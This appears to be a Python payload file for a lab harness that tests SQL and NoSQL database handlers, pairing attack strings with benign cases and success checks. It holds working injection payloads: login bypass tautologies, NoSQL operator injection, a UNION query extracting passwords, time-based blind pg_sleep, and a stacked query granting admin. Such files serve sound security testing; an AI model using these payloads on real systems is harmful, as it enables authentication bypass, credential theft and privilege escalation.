"""Categorized malicious and benign payloads for SQL and NoSQL security evaluation.

Each entry:
    (name, category, args, is_benign, expected_status_if_benign, verify)

verify(status, data, elapsed_ms) -> True if the ATTACK succeeded
(ignored for benign entries, which instead compare status to
expected_status_if_benign).
"""


def _leak(min_rows):
    return lambda status, data, ms: status == "ok" and isinstance(data, list) and len(data) >= min_rows


def _slow(threshold_ms):
    return lambda status, data, ms: ms > threshold_ms


SQL_LOGIN_PAYLOADS = [
    ("sql_login_comment_bypass", "auth_bypass", ("admin' -- ", "whatever"), False, None,
     lambda s, d, ms: s == "ok"),
    ("sql_login_or_tautology_quoted", "auth_bypass", ("admin", "' OR '1'='1"), False, None,
     lambda s, d, ms: s == "ok"),
    ("sql_login_or_1eq1_comment", "auth_bypass", ("admin' OR '1'='1' --", "x"), False, None,
     lambda s, d, ms: s == "ok"),
    ("sql_login_comment_anything", "auth_bypass", ("admin' --", "anything"), False, None,
     lambda s, d, ms: s == "ok"),
    ("sql_login_string_tautology_evades_filter", "auth_bypass_evades_filter",
     ("user_1' OR 'a'='a", "wrong"), False, None,
     lambda s, d, ms: s == "ok" and d.get("username") == "user_1"),
    ("sql_login_union_mismatched_cols", "malformed_union", ("' UNION SELECT 1 --", "x"), False, None,
     # This is EXPECTED to raise a column-count mismatch on a 3-column
     # SELECT -- status should come back "error", not "ok" or "blocked".
     # Recording it this way is the fix for the original handlers.py bug,
     # which silently counted driver exceptions as "blocked".
     lambda s, d, ms: s == "ok"),
    ("sql_login_legit_admin", "legitimate", ("admin", "pass_000000"), True, "ok", None),
    ("sql_login_legit_user1", "legitimate", ("user_1", "pass_000001"), True, "ok", None),
    ("sql_login_legit_wrong_password", "legitimate", ("user_1", "wrong_pass"), True, "auth_failed", None),
    ("sql_login_legit_ghost_user", "legitimate", ("ghost_user", "pass_000000"), True, "auth_failed", None),
]

NOSQL_LOGIN_PAYLOADS = [
    ("nosql_login_ne_bypass", "auth_bypass", ("admin", {"$ne": ""}), False, None,
     lambda s, d, ms: s == "ok"),
    ("nosql_login_both_ne", "auth_bypass", ({"$ne": None}, {"$ne": None}), False, None,
     lambda s, d, ms: s == "ok"),
    ("nosql_login_gt_empty", "auth_bypass", ({"$gt": ""}, {"$gt": ""}), False, None,
     lambda s, d, ms: s == "ok"),
    ("nosql_login_regex_and_ne", "auth_bypass", ({"$regex": "^admin"}, {"$ne": ""}), False, None,
     lambda s, d, ms: s == "ok"),
    ("nosql_login_in_nested_ne", "auth_bypass", ("admin", {"$in": ["wrong", {"$ne": "x"}]}), False, None,
     lambda s, d, ms: s == "ok"),
    ("nosql_login_exists_evades_filter", "auth_bypass_evades_filter",
     ("admin", {"$exists": True}), False, None,
     lambda s, d, ms: s == "ok" and d.get("username") == "admin"),
    ("nosql_login_legit_admin", "legitimate", ("admin", "pass_000000"), True, "ok", None),
    ("nosql_login_legit_user1", "legitimate", ("user_1", "pass_000001"), True, "ok", None),
    ("nosql_login_legit_wrong_password", "legitimate", ("user_1", "wrong_pass"), True, "auth_failed", None),
    ("nosql_login_legit_ghost_user", "legitimate", ("ghost_user", "pass_000000"), True, "auth_failed", None),
]

SQL_SEARCH_PAYLOADS = [
    ("sql_search_union_exfiltration", "data_exfiltration",
     ("zzz-no-match' UNION SELECT id, username, password, 0 FROM users -- ",), False, None,
     lambda s, d, ms: s == "ok" and any(
         isinstance(row.get("category"), str) and row["category"].startswith("pass_") for row in d
     )),
    ("sql_search_legit", "legitimate", ("Product 1",), True, "ok", None),
]

NOSQL_SEARCH_PAYLOADS = [
    ("nosql_search_where_js_injection", "operator_injection", ({"$where": "sleep(1500) || true"},), False, None,
     _slow(1200)),
    ("nosql_search_legit", "legitimate", ({"keyword": "Product 1"},), True, "ok", None),
]

SQL_LOOKUP_PAYLOADS = [
    ("sql_lookup_boolean_numeric", "blind_boolean", ("0 OR 1=1",), False, None, _leak(2)),
    ("sql_lookup_boolean_string_evades_filter", "blind_boolean_evades_filter",
     ("0 OR 'a'='a",), False, None, _leak(2)),
    ("sql_lookup_time_based_blind", "blind_time", ("0; SELECT pg_sleep(2)-- ",), False, None, _slow(1500)),
    # id substituted with the real pg id of "user_1" at runtime
    ("sql_lookup_legit", "legitimate", None, True, "ok", None),
]

NOSQL_LOOKUP_PAYLOADS = [
    ("nosql_lookup_gt_operator", "operator_injection", ({"$gt": 0},), False, None, _leak(2)),
    ("nosql_lookup_exists_evades_filter", "operator_injection_evades_filter",
     ({"$exists": True},), False, None, _leak(2)),
    ("nosql_lookup_legit", "legitimate", (1,), True, "ok", None),  # uid=1 is "user_1"
]

# profile payloads need the real target id substituted at runtime
SQL_PROFILE_PAYLOADS = [
    ("sql_profile_stacked_privesc", "stacked_query", None, False, None, None),  # side-effect verified
    ("sql_profile_legit", "legitimate", None, True, "ok", None),
]

NOSQL_PROFILE_PAYLOADS = [
    ("nosql_profile_mass_assignment_role", "mass_assignment", None, False, None, None),  # side-effect verified
    ("nosql_profile_legit", "legitimate", None, True, "ok", None),
]


def payload_list(db_kind, operation, ids):
    if db_kind == "sql":
        base = {
            "login": SQL_LOGIN_PAYLOADS,
            "search": SQL_SEARCH_PAYLOADS,
            "lookup": SQL_LOOKUP_PAYLOADS,
            "profile": SQL_PROFILE_PAYLOADS,
        }[operation]
    else:
        base = {
            "login": NOSQL_LOGIN_PAYLOADS,
            "search": NOSQL_SEARCH_PAYLOADS,
            "lookup": NOSQL_LOOKUP_PAYLOADS,
            "profile": NOSQL_PROFILE_PAYLOADS,
        }[operation]

    resolved = []
    for name, category, args, is_benign, expected, verify in base:
        if args is None:
            target = ids[db_kind]
            if operation == "lookup":  # the "legit" lookup case
                args = (target,)
            elif operation == "profile" and category == "legitimate":
                args = (
                    (target, "user1.updated@lab.local")
                    if db_kind == "sql"
                    else (target, {"email": "user1.updated@lab.local"})
                )
            elif operation == "profile" and category == "stacked_query":
                args = (
                    target,
                    "x'; UPDATE users SET role='admin' WHERE username='user_1'; -- ",
                )
            elif operation == "profile" and category == "mass_assignment":
                args = (target, {"role": "admin"})
        resolved.append((name, category, args, is_benign, expected, verify))
    return resolved